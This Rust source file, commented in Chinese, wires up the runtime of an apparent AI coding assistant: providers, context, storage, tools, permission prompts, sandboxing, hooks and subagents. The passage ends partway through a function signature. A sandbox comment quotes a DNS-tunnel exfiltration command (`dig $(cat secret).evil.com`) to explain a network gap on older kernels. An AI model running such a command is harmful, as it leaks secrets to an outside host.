//! Runtime 组装：根据 CLI 参数与环境变量构造 `Runtime`。
//!
//! 组装顺序：config → provider → context → storage → tools → policy/prompter/audit
//! → `RuntimeBuilder`。

pub use super::provider_setup::{
    build_hook_registry_with_audit, build_prompt_pipeline, build_rewake_scheduler,
};
pub use super::session_load::SessionLoadMode;

use super::provider_setup::{
    build_main_provider, build_small_provider, load_and_inject_project_doc,
};
use super::session_load::load_session_by_mode;
use anyhow::{Context, Result};
use camino::Utf8PathBuf;
use minicoding_core::config::{RuntimeConfig, config_hash};
use minicoding_core::context::{ContextManagerImpl, SimpleContextManager};
use minicoding_core::hooks::HookRegistry;
use minicoding_core::memory::{MemoryStore, SessionSummarizer};
use minicoding_core::model::{MemoryError, ToolError};
use minicoding_core::policy::{
    BuiltinPolicy, InteractivePrompter, NonInteractivePrompter, PermissionMode, PermissionPolicy,
    PermissionPrompter, ReplayPolicy,
};
use minicoding_core::provider::{BoxFuture, LlmProvider, Tokenizer};
use minicoding_core::runtime::{Runtime, RuntimeBuilder};
use minicoding_core::sandbox::{SandboxDriver, SandboxPolicy};
use minicoding_core::storage::AuditSink;
use minicoding_core::tool::ToolRegistry;
use minicoding_providers::{OLLAMA_PROVIDER_ID, RetryConfig, RetryProvider, TiktokenTokenizer};
use minicoding_store::{
    AutoCategory, AutoMemory, LongTermMemory, SessionSummarizerImpl, StorageBundle,
};
use minicoding_tools::{
    AutoMemoryWriter, MemoryCategory, MemoryWrite, register_readonly_tools, register_shell_tools,
    register_task_tools, register_write_tools,
};
use std::io::IsTerminal;
use std::sync::Arc;

/// `AutoMemory` → `AutoMemoryWriter` 适配器。
///
/// 桥接 `minicoding-tools` 的 `AutoMemoryWriter` trait 与 `minicoding-memory`
/// 的 `AutoMemory` 具体实现（`MemoryCategory` → `AutoCategory` 转换）。
struct AutoMemoryAdapter {
    inner: Arc<AutoMemory>,
}

impl AutoMemoryWriter for AutoMemoryAdapter {
    fn add_entry(
        &self,
        topic: String,
        content: String,
        category: MemoryCategory,
        confidence: f64,
        source: Option<String>,
    ) -> BoxFuture<'_, Result<usize, ToolError>> {
        Box::pin(async move {
            let cat = match category {
                MemoryCategory::Correction => AutoCategory::Correction,
                MemoryCategory::Pitfall => AutoCategory::Pitfall,
                MemoryCategory::Pref => AutoCategory::Pref,
                MemoryCategory::Decision => AutoCategory::Decision,
            };
            self.inner
                .add_entry_with_source(topic, content, cat, confidence, source)
                .await
                .map_err(|e: MemoryError| ToolError::Exec(format!("auto memory: {e}")))
        })
    }
}

/// SDK 侧真实工具装配（测试守卫与生产共用，与 Server 共享同一注册表）。
///
/// 注册集：readonly + ui + write + shell + git + web(optional) + task + memory.write + skill.*。
#[must_use]
pub fn assemble_sdk_tool_registry(
    event_bus: &minicoding_core::runtime::EventBus,
    long_term_store: Arc<dyn MemoryStore>,
    auto_memory: Arc<AutoMemory>,
    skill_store: Arc<dyn minicoding_core::skill::SkillStore>,
) -> ToolRegistry {
    let mut tools = ToolRegistry::new();
    register_readonly_tools(&mut tools);
    minicoding_tools::register_ui_tools(&mut tools);
    register_write_tools(&mut tools);
    register_shell_tools(&mut tools);
    // git 工具组（git.diff 只读 / git.apply 写入）
    minicoding_tools::register_git_tools(&mut tools);
    // web 工具组（web.fetch/search，需 `web` feature）
    #[cfg(feature = "web")]
    minicoding_tools::register_web_tools(&mut tools);
    // 任务管理工具（SideEffect::None，单 in_progress 约束 + 依赖图成环检测）
    // 注入 EventBus clone，task.create/update 成功后广播 TaskUpdated
    register_task_tools(&mut tools, Some(event_bus.clone()));
    // 6b. 注册 memory.write 工具（long_term + auto memory）
    //     long_term 走 MemoryStore trait（C-23：经 Ask 权限）；
    //     auto 走 AutoMemoryWriter trait（C-27：默认 Allow，指令性内容降级 Ask）。
    let auto_store: Arc<dyn AutoMemoryWriter> = Arc::new(AutoMemoryAdapter { inner: auto_memory });
    tools.register(Arc::new(MemoryWrite::new(long_term_store, auto_store)));
    // 6c. 注册技能工具（skill.list / skill.read，SideEffect::None 只读）
    minicoding_tools::register_skill_tools(&mut tools, skill_store);
    // 6d. 注册会话级溢出日志分页回读工具（spill.read，与 ToolOutputSpillMiddleware 配套，不放宽 fs.read 沙箱）
    tools.register(Arc::new(minicoding_core::tool::SpillRead::new()));
    // 6e. 注册纯 Rust 代码骨架图工具（repo.map，Personalized PageRank）与可选 Agent 侧 LSP 工具
    minicoding_tools::register_repo_map_tool(&mut tools);
    #[cfg(feature = "lsp-client")]
    minicoding_tools::register_lsp_tools(&mut tools, minicoding_tools::LspClientManager::shared());
    tools
}

/// 从 CLI 参数构建 `Runtime`。
///
/// `provider_override` 覆盖 `config.provider.default`（`--provider`），
/// 决定调用哪家 provider 的 API 协议（`openai`/`anthropic`/`ollama`）。
/// `provider_name_override` 覆盖 `config.provider.name`（`--provider-name`），
/// 设置自定义显示名用于日志/metrics，不影响协议分派。
/// `mode` 控制会话加载方式（`--resume`/`--replay`/`--fork-session`）。
/// `sandbox_override` 为 `Some` 时覆盖默认沙箱策略（`exec --sandbox` 用），
/// 为 `None` 时用默认 `WorkspaceWrite { workdir, [] }`。
/// `start_in_plan_mode = true` 时初始 `PermissionMode::Plan`（`--plan`）。
/// 预加载会话时，调用方需在 `build_runtime` 后调用 `Runtime::restore_history`
/// 将消息注入上下文管理器。
///
/// # Errors
/// API key 缺失、provider 构造失败、存储目录不可用、会话不存在或加载失败时返回错误。
/// `@memory` BM25 检索查询槽位（每轮 turn 前写入当前用户输入）。
pub type MemoryQuerySlot = Arc<std::sync::Mutex<Option<String>>>;

#[allow(clippy::needless_pass_by_value)]
#[allow(clippy::too_many_lines)]
#[allow(clippy::too_many_arguments)]
fn inner_build_runtime(
    provider_override: Option<&str>,
    provider_name_override: Option<&str>,
    api_base: Option<&str>,
    api_key: Option<&str>,
    model: Option<&str>,
    workdir: &str,
    system: Option<&str>,
    mode: &SessionLoadMode,
    // sandbox feature 关闭时该参数无消费方（避免 unused 告警）
    #[cfg_attr(not(feature = "sandbox"), allow(unused_variables))] sandbox_override: Option<
        SandboxPolicy,
    >,
    start_in_plan_mode: bool,
    prompter_override: Option<Arc<dyn PermissionPrompter>>,
    // 沙箱 fail-closed（`true` → 沙箱不可用/初始化失败拒绝执行）。
    // exec/CI 场景注入，交互式场景默认 `false` 保持向后兼容。
    #[cfg_attr(not(feature = "sandbox"), allow(unused_variables))] sandbox_fail_closed: bool,
) -> Result<(Runtime, Option<MemoryQuerySlot>)> {
    // 1. 加载配置（CLI 参数 > 环境变量 > config.toml > last-known-good > 内置默认）。
    let mut config = match minicoding_core::config::load_config() {
        Ok(c) => c,
        Err(e) => {
            eprintln!("警告: 配置文件解析失败，已回退默认值（provider 与模型将被重置）: {e}");
            RuntimeConfig::default()
        }
    };
    // 环境变量快捷覆盖
    if let Ok(base) = std::env::var("OPENAI_API_BASE") {
        config.provider.api_base = base;
    }
    if let Ok(key) = std::env::var("OPENAI_API_KEY") {
        config.provider.api_key = key;
    }
    if let Ok(m) = std::env::var("OPENAI_MODEL") {
        config.provider.model = m;
    }
    // 自定义 provider 显示名（env: MINICODING_PROVIDER_NAME）
    if let Ok(name) = std::env::var("MINICODING_PROVIDER_NAME") {
        config.provider.name = Some(name);
    }
    // CLI 参数覆盖
    if let Some(base) = api_base {
        config.provider.api_base = base.to_string();
    }
    if let Some(key) = api_key {
        config.provider.api_key = key.to_string();
    }
    if let Some(m) = model {
        config.provider.model = m.to_string();
    }
    // `--provider` 覆盖 `config.provider.default`
    if let Some(p) = provider_override {
        config.provider.default = p.to_string();
    }
    // `--provider-name` 覆盖 `config.provider.name`（自定义显示名）
    if let Some(n) = provider_name_override {
        config.provider.name = Some(n.to_string());
    }

    // 2. 校验 API key：CLI/env 未提供时尝试 OS keyring / 文件 fallback（C-04）
    //    Ollama 本地模型无需 API key（本地 `/api/chat` 不鉴权），跳过校验。
    let provider_kind = config.provider.default.as_str();
    let is_ollama = provider_kind == OLLAMA_PROVIDER_ID;
    if !is_ollama
        && config.provider.api_key.is_empty()
        && let Some(key) = super::cred::load_api_key().context("加载凭证失败")?
    {
        config.provider.api_key = key;
    }
    if !is_ollama && config.provider.api_key.is_empty() {
        anyhow::bail!(
            "API key 未配置：请设置 OPENAI_API_KEY 环境变量，或在 config.toml 中配置 api_key"
        );
    }

    // 3. 构造 provider（按 `config.provider.default` 分派）
    //    三家 provider 统一包装 `RetryProvider` 装饰器（C-13：bounded retries，
    //    `max_retries` 上限防止死循环）。Arc 共享：主推理 + L2 摘要压缩复用同一实例。
    let main_provider: Arc<dyn LlmProvider> =
        build_main_provider(provider_kind, &config.provider).context("provider 构造失败")?;
    // 用 RetryProvider 包装（C-13：bounded retries，指数退避 + 429 Retry-After）
    let retry_config = RetryConfig {
        max_retries: config.provider.max_retries,
        initial_backoff_ms: 500,
        max_backoff_ms: 30_000,
        request_timeout: std::time::Duration::from_secs(config.provider.timeout_sec),
    };
    let main_provider: Arc<dyn LlmProvider> =
        Arc::new(RetryProvider::new(main_provider, retry_config.clone()));

    // 主 provider 的 `Arc<dyn LlmProvider>` 视图：供 RoleRouter、SessionSummarizer 与 Subagent 复用。
    let main_provider_view: Arc<dyn LlmProvider> = main_provider.clone();
    let role_router = crate::sdk::provider_setup::build_role_router(
        provider_kind,
        &config.provider,
        main_provider_view.clone(),
        &retry_config,
    );

    // 3b. 构造 small provider（[provider.small] 独立小 LLM 配置）
    //     未配置时退化为 `None`，由后续逻辑回退到主 provider。
    //     配置 `api_base`/`api_key` 为 `None` 时继承主 provider（典型：同一 OpenAI
    //     账号但换便宜模型做摘要/压缩，降本见 `design.md` §3.8）。
    //     small provider 始终用 OpenAI 兼容协议（摘要/压缩通常用便宜 OpenAI 模型）；
    //     如需用其他 provider 做摘要，后续可在 `[provider.small]` 加 `kind` 字段。
    let small_provider: Option<Arc<dyn LlmProvider>> = match &config.provider.small {
        Some(small_cfg) => match build_small_provider(small_cfg, &config.provider) {
            Ok(p) => {
                let p: Arc<dyn LlmProvider> = Arc::new(p);
                // small provider 也包装 RetryProvider（与主 provider 一致的错误恢复策略）
                Some(Arc::new(RetryProvider::new(
                    p,
                    RetryConfig {
                        max_retries: config.provider.max_retries,
                        initial_backoff_ms: 500,
                        max_backoff_ms: 30_000,
                        request_timeout: std::time::Duration::from_secs(
                            config.provider.timeout_sec,
                        ),
                    },
                )))
            }
            Err(e) => {
                tracing::warn!(
                    error = %e,
                    "small provider 构造失败，摘要/压缩回退到主 provider"
                );
                None
            }
        },
        None => None,
    };
    // 摘要用 provider：优先 `[provider.roles.summarizer]`，次选 `[provider.small]`，最后回退主 provider。
    let summary_provider: Arc<dyn LlmProvider> = if config
        .provider
        .roles
        .contains_key(&minicoding_core::config::ModelRole::Summarizer)
    {
        role_router.resolve(minicoding_core::config::ModelRole::Summarizer)
    } else {
        small_provider
            .clone()
            .map_or_else(|| main_provider_view.clone(), |p| p)
    };

    // 4. 解析 workdir（提前到 context manager 之前，供 ProjectDocLoader 使用）
    //    canonicalize 失败时（目录不存在或相对路径无法规范化）回退到
    //    `current_dir().join(workdir)`——不能保留原始相对值：后续权限层
    //    `resolve_under` 依赖绝对路径做越界判定，相对路径会与进程 cwd 隐式
    //    绑定，导致"工作目录内的写入被判越界"（见 CLI 单次验证发现）。
    let workdir_path = match Utf8PathBuf::from(workdir).canonicalize_utf8() {
        Ok(p) => p,
        Err(_) => std::env::current_dir()
            .ok()
            .and_then(|cwd| {
                // 目录可能尚不存在（如 `--workdir new-dir` 首次运行）：退化为绝对路径拼接
                let joined = cwd.join(workdir);
                if joined.is_absolute() {
                    Utf8PathBuf::from_path_buf(joined).ok()
                } else {
                    None
                }
            })
            .unwrap_or_else(|| Utf8PathBuf::from(workdir)),
    };

    // 4b. 加载项目文档（AGENTS.md 分层加载）
    //     从 repo_root 到 cwd 逐级加载，注入 system 段包裹 <project_doc> 边界（C-05）。
    //     加载失败不阻塞启动（best effort，记 warn 日志）。
    //
    //     `extensions` feature 启用时走 PromptPipeline 路径，project_doc 由
    //     `ProjectRulesContributor` 注入（包裹 `<project_doc>` 边界），无需在此
    //     预注入到 system_prompt。`extensions` 未启用时走旧路径（静态注入）。
    let base_system = system.map_or_else(
        || "You are minicoding, a terminal AI coding assistant.".to_string(),
        std::string::ToString::to_string,
    );
    let system_prompt = load_and_inject_project_doc(&workdir_path, &base_system);

    // 4b-0. Auto memory 实例（B2 接线）：`AutoMemoryContributor`（prompt 注入）与
    //     `memory.write` 工具（6b 步）共享同一实例，写入后下一轮 system 即见新条目
    //     （AutoMemory 内部 mtime 缓存保证零重复 IO）。
    let auto_memory: Arc<AutoMemory> = Arc::new(AutoMemory::default());

    // `@memory` BM25 检索查询槽位与长期记忆句柄（供 PromptPipeline 与 memory.write 工具共享）。
    let memory_query_slot: Arc<std::sync::Mutex<Option<String>>> =
        Arc::new(std::sync::Mutex::new(None));
    // 检索语料扩展为 auto + long_term 分节（与 6b 的 memory.write 共享实例）
    let long_term_store: Arc<dyn MemoryStore> = Arc::new(LongTermMemory::default());

    // 4b2. 构造技能存储（声明式 SKILL.md，`SkillStore` trait 实现在 memory）。
    //      全局 `~/.minicoding/skills` + 项目 `<workdir>/.minicoding/skills` 两级；
    //      `MINICODING_HOME` 无法确定时退化为空技能存储（零开销）。
    let skill_store: Arc<dyn minicoding_core::skill::SkillStore> =
        match minicoding_store::skills::DiskSkillStore::new(&workdir_path) {
            Ok(s) => Arc::new(s),
            Err(_) => Arc::new(minicoding_core::skill::NoopSkillStore),
        };

    let prompt_pipeline = if system.is_some() {
        None
    } else {
        build_prompt_pipeline(
            &workdir_path,
            auto_memory.clone(),
            long_term_store.clone(),
            memory_query_slot.clone(),
            &skill_store,
        )
    };

    // 4b. 按 config.storage.backend 构造统一存储包（JSONL 或 SQLite WAL，含审计 sink）。
    let storage_bundle =
        StorageBundle::open_default(config.storage.backend).context("初始化存储后端失败")?;
    let audit: Arc<dyn AuditSink> = storage_bundle.audit_sink();

    // 4c. 预构造沙箱对 + Hook registry（提前到 ctx 构造前）：
    //     ContextManagerImpl 需注入 Hook registry 以派发 PreCompact/PostCompact
    //     事件，而 registry 构造需要 sandbox_pair（Hook 子进程 OS 沙箱）。
    //     原 11a 步的构造移至此；11a 步保留 sandbox_pair 供 subagent/Runtime 注入。
    //     sandbox feature 未启用时 pair 为 None（Hook 子进程无 OS 隔离，同旧行为）。
    let sandbox_pair: Option<(Arc<dyn SandboxDriver>, SandboxPolicy)> = {
        #[cfg(feature = "sandbox")]
        {
            let policy = sandbox_override.unwrap_or_else(|| SandboxPolicy::WorkspaceWrite {
                workdir: workdir_path.clone(),
                writable: Vec::new(),
            });
            let driver: Arc<dyn SandboxDriver> = Arc::from(minicoding_sandbox::detect_driver());
            //  会话启动时若 OS 沙箱未硬化（Windows / 无 landlock /
            // 降级 NoopDriver），打印显著警告——用户有权知道自己是否在"裸奔"，
            // 而非等主动执行 `doctor --security` 才看到。
            if !driver.is_hardened() {
                tracing::warn!(
                    driver = driver.id(),
                    "OS 沙箱未硬化（is_hardened=false）：仅应用层权限生效，\
                     无内核级文件/网络隔离。建议在 Linux（landlock）或受信容器中运行；\
                     详情见 `minicoding doctor --security`（security.md §8）"
                );
            }
            //  Linux 上 Landlock 网络原语需 ABI≥4（内核 6.7+）——
            // 旧内核下沙箱子进程 TCP/UDP/DNS 全部开放（DNS 隧道 `dig $(cat
            // secret).evil.com` 通道保留）。 的"未硬化"警告不区分网络子项，
            // 此处显式补充，防用户误以为旧内核上网络也受沙箱约束。
            #[cfg(target_os = "linux")]
            if driver.is_hardened() && !minicoding_sandbox::linux::net_restriction_supported() {
                tracing::warn!(
                    "Linux 内核不支持 Landlock 网络原语（需 ABI≥4 / 6.7+）：\
                     沙箱子进程的网络（TCP/UDP/DNS）不受 OS 沙箱约束。\
                     若需断网隔离，建议升级内核或使用 `--features seccomp` 编译"
                );
            }
            Some((driver, policy))
        }
        #[cfg(not(feature = "sandbox"))]
        {
            None
        }
    };
    let hook_registry: Option<Arc<dyn HookRegistry>> =
        build_hook_registry_with_audit(&config.hooks, sandbox_pair.as_ref(), audit.clone());

    // 5. 构造 context manager（2/3：ContextManagerImpl + 4 级压缩 + 熔断）
    //    注入 TiktokenTokenizer 做精确 token 计数；L2 摘要 provider 用 small（如有）
    //    降本，回退到主 provider。分词器构造失败时降级为 SimpleContextManager（无压缩）。
    //
    //    `extensions` feature 启用时注入 PromptPipeline（动态 system prompt，9 段拼接）；
    //    未启用时走静态 `system_prompt`（已含 project_doc 注入）。
    //
    //    B1：tokenizer 提前构造并保底——子 Agent runner（11b-0 步）需同一实例；
    //    tiktoken 不可用时子代理退化为字符计数分词（仅影响预算精度，不影响正确性）。
    let tokenizer: Option<Arc<dyn Tokenizer>> =
        match TiktokenTokenizer::new_for_model(&config.provider.model) {
            Ok(t) => Some(Arc::new(t)),
            Err(e) => {
                tracing::warn!(
                    "Tiktoken 分词器构造失败（{e}），主上下文降级 SimpleContextManager，\
                     子代理降级字符计数分词"
                );
                None
            }
        };
    let ctx: Arc<dyn minicoding_core::context::ContextManager> = match tokenizer.clone() {
        Some(tokenizer) => {
            // Always derive context_window from the main conversation provider (not summary_provider).
            let context_window = main_provider.capabilities().context_window;
            let mut mgr = ContextManagerImpl::new(
                system_prompt.clone(),
                tokenizer,
                context_window,
                Some(summary_provider.clone()),
            )
            .with_circuit_breaker_config(minicoding_core::context::CircuitBreakerConfig {
                fail_threshold: config.context.compress_breaker_fail_threshold,
                force_end_threshold: config.context.compress_breaker_force_end_threshold,
                thrash_threshold: config.context.compress_breaker_thrash_threshold,
                cooldown: std::time::Duration::from_secs(
                    config.context.compress_breaker_cooldown_sec,
                ),
            })
            .with_summarize_config(minicoding_core::context::SummarizeConfig {
                ratio: config.context.summarize_ratio,
                max_summary_tokens: config.context.summarize_max_tokens,
                llm_timeout_secs: config.context.summarize_timeout_secs,
            })
            .with_budget_ratio(f64::from(config.context.budget_ratio))
            .with_hook_registry(hook_registry.clone());
            mgr.set_audit(audit.clone());
            let mgr = if let Some((pipeline, ctx_template)) = prompt_pipeline {
                mgr.with_prompt_pipeline(pipeline, ctx_template)
            } else {
                mgr
            };
            Arc::new(mgr)
        }
        None => Arc::new(SimpleContextManager::new(system_prompt.clone())),
    };

    // 6. 从统一存储包获取 Storage + EventStore + SnapshotStore
    let storage = storage_bundle.storage();
    let event_store = storage_bundle.event_store();
    let snapshot_store = storage_bundle.snapshot_store();

    // 6. 构造 tool registry
    //    EventBus 提前创建，clone 给 task store 用于广播 `TaskUpdated`，
    //    原件传入 RuntimeBuilder（EventBus 内部是 broadcast::Sender，clone 共享通道）。
    let event_bus = minicoding_core::runtime::EventBus::new();
    let tools = assemble_sdk_tool_registry(
        &event_bus,
        long_term_store.clone(),
        auto_memory.clone(),
        skill_store.clone(),
    );

    // 7. 构造权限策略 + 交互器（C-01：副作用必须经权限）
    //    TTY → InteractivePrompter（stdin 读 y/n）；非 TTY → NonInteractivePrompter
    //    （恒 Deny，CI 安全默认，见 design.md §9.2）
    //    `--replay` 无 `--allow-side-effects` → ReplayPolicy 包装 BuiltinPolicy，
    //    强制 Deny 所有副作用工具（C-06）。
    let builtin: Arc<dyn PermissionPolicy> = Arc::new(BuiltinPolicy::new());
    let policy: Arc<dyn PermissionPolicy> = match mode {
        SessionLoadMode::Replay {
            allow_side_effects: false,
            ..
        } => {
            tracing::warn!(
                "--replay 模式：副作用工具已禁用（C-06），使用 --allow-side-effects 显式启用"
            );
            Arc::new(ReplayPolicy::new(builtin))
        }
        _ => builtin,
    };
    let prompter: Arc<dyn PermissionPrompter> = match prompter_override {
        Some(p) => p,
        None if std::io::stdin().is_terminal() => Arc::new(InteractivePrompter::new()),
        None => {
            tracing::warn!("stdin 非 TTY，切换为 NonInteractivePrompter（副作用工具将被拒绝）");
            Arc::new(NonInteractivePrompter::new())
        }
    };

    // 8. 按 mode 加载会话（b：resume/replay/fork）
    //     - Resume/Replay：原 id，原存储文件追加写；
    //     - Fork：新 id，复制前缀消息到新文件（原文件不变）。
    //     消息不在此处注入上下文，由调用方 `restore_history` 完成回填。
    //     Event Sourcing（§25.4）：Resume/Replay 优先走 snapshot + 事件流重放，
    //     旧会话无事件流时回退到消息日志（`session_from_messages`）。
    let config_hash_val = config_hash(&config);
    let session =
        load_session_by_mode(&storage_bundle, mode, workdir_path.clone(), config_hash_val)?;

    // 10. 构造 SessionSummarizer（会话结束时生成摘要落盘 index.json）
    //     primary = small provider（如有，便宜模型降本），secondary = 主 provider
    //     （降级兜底）。降级链终端为启发式兜底（C-29），永不失败。
    //     small_provider 已 clone 给 summary_provider；此处再用 main_provider_view
    //     作为 secondary。
    let summarizer_primary: Arc<dyn LlmProvider> = summary_provider.clone();
    let summarizer: Arc<dyn SessionSummarizer> = Arc::new(SessionSummarizerImpl::new(
        summarizer_primary,
        Some(main_provider_view),
    ));

    // 11. 组装 Runtime（provider/ctx 已是 Arc，直接传入）
    //     `config` 在此处 move 进 builder，所有需读 `config` 字段的逻辑（如 hooks）
    //     必须在 move 之前完成（见下方 hooks registry 提前构建）。
    //     B1：先克隆一份给子 Agent runner（子配置在此基础上 max_tool_iters 减半）。
    let child_config = config.clone();
    let initial_mode = if start_in_plan_mode {
        PermissionMode::Plan
    } else {
        PermissionMode::Default
    };

    // 11a. 预构建 Hook registry（`hooks` feature 启用时）
    //      必须在 `config` move 进 builder 之前读 `config.hooks`。
    //      未启用 hooks feature 时不构建（RuntimeBuilder 默认 NoopHookRegistry）。
    //      构造时机后移至 sandbox_pair 就绪后（见下），便于注入 OS 沙箱。

    // 11a-2. 启动配置文件监听（热更新，best-effort：监听失败不阻塞启动）
    //        `ConfigWatcher::start` 内部捕获错误并降级为空壳，故结果直接注入。
    //        复用上方 `event_bus` 的 clone（原件在下方 move 进 builder）。
    //        config_path 复用给 `RuntimeBuilder::with_config_path`（
    //        turn 边界白名单热更新读取同一 config.toml 文件）。
    //        注：sandbox_pair + hook_registry 已在 4c 步（行 348-353）预构建，
    //        此处不再重复（为 PreCompact/PostCompact Hook 提前到 ctx 构造前）。
    let config_path = minicoding_core::paths::config_path()
        .unwrap_or_else(|_| camino::Utf8PathBuf::from("config.toml"));
    let config_watcher =
        minicoding_core::config::ConfigWatcher::start(&config_path, event_bus.clone());

    // 11b-0. 构造子 Agent runner（B1：替换 NoopSubagentRunner 默认，F2 扇出上限 4）。
    //        内层 `InProcessSubagentRunner` 组装嵌套 Runtime；外层包
    //        `WorktreeSubagentRunner`（worktree 隔离装饰器，非 git 目录自动
    //        降级 Shared）。沙箱驱动/策略、provider/prompter/policy/audit/config
    //        全部继承父会话（C-01/C-22 不因嵌套而失效）。
    //        注入必须在 `build()` 之前——`task.spawn` 工具经 `rt.subagent_runner()`
    //        拿到的引用即此处注入的实现（12 步）。
    //        sandbox_pair 来自 4c 步预构建（行 348），此处直接使用。
    let child_tokenizer: Arc<dyn Tokenizer> = tokenizer
        .clone()
        .unwrap_or_else(super::subagent::fallback_tokenizer);
    let subagent_inner = super::subagent::InProcessSubagentRunner::new(
        main_provider.clone(),
        child_tokenizer,
        system_prompt.clone(),
        storage.clone(),
        prompter.clone(),
        policy.clone(),
        audit.clone(),
        // 11b 步还需同一 driver/policy 注入父 Runtime，此处克隆（Arc 廉价）。
        sandbox_pair.clone(),
        child_config,
        workdir_path.clone(),
        // 子 Agent 继承父权限模式（Plan 模式下子级保持只读硬门）。
        initial_mode,
    )
    .with_role_router(role_router);
    let subagent_runner: Arc<dyn minicoding_core::agent::SubagentRunner> = Arc::new(
        minicoding_tools::WorktreeSubagentRunner::new(
            Arc::new(subagent_inner),
            workdir_path.clone(),
        )
        .with_setup_hook(config.tools.allow_worktree_setup_hook),
    );

    let mut builder = RuntimeBuilder::new()
        .provider(main_provider)
        .context(ctx)
        .storage(storage.clone())
        .tools(tools)
        //  CLI flag/env 覆盖过模型时登记显式覆盖——turn 边界热更新
        // 不再回退 config.toml 的 model 值（AGENTS.md §3.8 优先级）。
        .with_explicit_overrides(
            if model.is_some() || std::env::var_os("OPENAI_MODEL").is_some() {
                &["provider.model"][..]
            } else {
                &[][..]
            },
        )
        .config(config)
        .workdir(workdir_path.clone())
        .policy(policy)
        .prompter(prompter)
        .audit(audit)
        .session_summarizer(summarizer)
        .permission_mode(initial_mode)
        .events(event_bus)
        .subagent_runner(subagent_runner)
        .with_config_watcher(config_watcher)
        .with_config_path(config_path)
        .skill_store(skill_store.clone())
        .with_async_rewake_scheduler(build_rewake_scheduler())
        .with_policy_persist(minicoding_core::paths::policy_path().ok().map(|p| {
            std::sync::Arc::new(minicoding_core::policy::PolicyPersist::with_workdir(
                p,
                workdir_path.clone(),
            ))
        }))
        .event_store(event_store)
        .snapshot_store(snapshot_store)
        .with_tool_middleware(Arc::new(
            minicoding_core::tool::ToolOutputSpillMiddleware::default(),
        ));

    if let Some(outbox) = storage_bundle.atomic_outbox() {
        builder = builder.atomic_outbox(outbox);
    }

    #[cfg(feature = "lsp-client")]
    {
        builder = builder.with_tool_middleware(Arc::new(
            minicoding_tools::LspDiagnosticsMiddleware::new(
                minicoding_tools::LspClientManager::shared(),
            ),
        ));
    }

    // 11b. 注入沙箱驱动 + 策略（C-22：沙箱为第二道防线）
    //      与 11b-0 共用同一 driver/policy 实例（父子沙箱行为严格一致）。
    #[cfg(feature = "sandbox")]
    if let Some((driver, sandbox_policy)) = sandbox_pair {
        builder = builder
            .sandbox_driver(driver)
            .sandbox_policy(sandbox_policy)
            // 沙箱 fail-closed（exec/CI 场景沙箱不可用即拒绝）
            .sandbox_fail_closed(sandbox_fail_closed)
            // 注入领域级 denial 检测与熔断（sandbox 签名库 + C-30 熔断）
            .sandbox_denial_detector(Arc::new(minicoding_sandbox::DenialDetector::new()))
            .sandbox_denial_breaker(Arc::new(
                minicoding_sandbox::SandboxCircuitBreaker::default_thresholds(),
            ));
    }

    // 11c. 注入 journal（`file-undo` feature 启用时，C-28：/undo 可用）
    #[cfg(feature = "file-undo")]
    {
        let journal: Arc<dyn minicoding_core::journal::Journal> = Arc::new(
            minicoding_core::journal::FileChangeJournal::new(Some(workdir_path.clone())),
        );
        builder = builder.journal(journal);
    }

    // 11c-2. 注入独立 Shadow Git 检查点存储（支持 `/rewind` 与 `/redo-rewind`）
    if let Ok(cp_store) = minicoding_store::ShadowGitCheckpointStore::open_default() {
        builder = builder.checkpoint_store(Arc::new(cp_store));
    }

    // 11d. 注入 Hook 注册表（`hooks` feature 启用时）
    //      `hook_registry` 在 4c 步预构建（`Option<Arc<dyn>>`；ctx 侧已复用同一实例）。
    #[cfg(feature = "hooks")]
    {
        if let Some(registry) = &hook_registry {
            let hook_count = registry.count();
            if hook_count > 0 {
                tracing::info!(hook_count, "hooks 已加载并注入 Runtime");
            }
            builder = builder.hook_registry(registry.clone());
        }
    }

    // 11e. 注入 ExtensionHost（`extensions` feature 启用时）
    //      `BundledExtensionHost` 管理进程内 first-party 扩展生命周期。
    //      当前 M8 阶段仅注入空 host（无扩展加载），后续可从
    //      `~/.minicoding/extensions/` 加载扩展并 `load_with_extension`。
    //      `shutdown_all` 由 CLI 在会话退出前通过持有的 `Arc<BundledExtensionHost>` 调用。
    #[cfg(feature = "extensions")]
    {
        let host: Arc<minicoding_core::extension::BundledExtensionHost> =
            Arc::new(minicoding_core::extension::BundledExtensionHost::new());
        builder = builder.extension_host(host);
    }

    if let Some(s) = session {
        builder = builder.session(s);
    }
    let mut rt = builder.build().map_err(anyhow::Error::msg)?;

    // 12. 补注册依赖 Runtime 自身引用的工具
    //     `plan.exit` 与 `task.spawn` 需 `plan_controller()`/`subagent_runner()`，
    //     只能在 Runtime 构造后注册（chicken-and-egg：tools ↔ Runtime 互依）。
    //     直接构造工具实例并调 `register_dynamic_tool`，绕过 `register_plan_tools`/
    //     `register_spawn_tool` 的 `&mut ToolRegistry` 签名约束。
    let plan_controller = rt.plan_controller();
    let subagent_runner = rt.subagent_runner();
    rt.register_dynamic_tool(Arc::new(minicoding_tools::PlanExit::new(
        plan_controller.clone(),
    )));
    rt.register_dynamic_tool(Arc::new(minicoding_tools::TaskSpawn::new(
        subagent_runner,
        plan_controller,
    )));

    Ok((rt, Some(memory_query_slot)))
}

/// [`build_runtime`] 的扩展版——同时返回
/// `@memory` 检索查询槽位句柄（extensions 未启用时为恒空槽位，无害）。
/// 调用方在每轮 turn 前把用户输入写入槽位，`AutoMemoryContributor` 即以
/// BM25 检索 top 条目注入而非全量渲染。
///
/// # Errors
/// 同 [`build_runtime`]。
#[allow(clippy::type_complexity)] // 槽位类型即契约本体
#[allow(clippy::too_many_arguments)] // 透传 inner_build_runtime 参数
pub fn build_runtime_with_memory_slot(
    provider_override: Option<&str>,
    provider_name_override: Option<&str>,
    api_base: Option<&str>,
    api_key: Option<&str>,
    model: Option<&str>,
    workdir: &str,
    system: Option<&str>,
    mode: &SessionLoadMode,
    sandbox_override: Option<SandboxPolicy>,
    start_in_plan_mode: bool,
    prompter_override: Option<Arc<dyn PermissionPrompter>>,
) -> anyhow::Result<(Runtime, Arc<std::sync::Mutex<Option<String>>>)> {
    inner_build_runtime(
        provider_override,
        provider_name_override,
        api_base,
        api_key,
        model,
        workdir,
        system,
        mode,
        sandbox_override,
        start_in_plan_mode,
        prompter_override,
        false,
    )
    .map(|(rt, slot)| {
        (
            rt,
            slot.unwrap_or_else(|| Arc::new(std::sync::Mutex::new(None))),
        )
    })
}

/// 兼容入口：不关心记忆检索槽位的调用方使用。
///
/// # Errors
/// 同 [`inner_build_runtime`]。
#[allow(clippy::too_many_arguments)] // 透传 inner_build_runtime 参数
pub fn build_runtime(
    provider_override: Option<&str>,
    provider_name_override: Option<&str>,
    api_base: Option<&str>,
    api_key: Option<&str>,
